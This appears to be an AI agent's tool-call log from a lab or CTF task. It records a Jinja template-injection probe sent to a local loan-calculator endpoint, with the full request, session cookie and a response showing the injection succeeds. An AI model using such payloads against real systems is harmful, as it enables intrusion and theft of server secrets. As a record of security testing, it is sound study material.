# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: oracle_request_environ_check
- **Call ID**: 3JDKB0eJn9rFYShzfY8asLjHD8c

## Parameters

Parameter generation took **10.84s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "oracle_request_environ_check",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%if 'environ' in (request ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "timeout": 10,
    "redirect-times": 0
  },
  "call_expectations": "~3s; 200 with 149 means 'environ' found in request str repr; 200 with 49 means not found; 400 or 500 means payload failed filter or Jinja error"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%if 'environ' in (request ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (417 bytes):
GET /total_loan_payments?principal=%7B%25if+%27environ%27+in+%28request+~+%27%27%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 183ns, connect: 182.923µs, server: 11.300503ms, total: 12.503246ms
[info] response: HTTP/1.1 200 OK (body size: 134)
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-2217324278.txt
[info] response packet (377 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 05:14:35 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "149" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
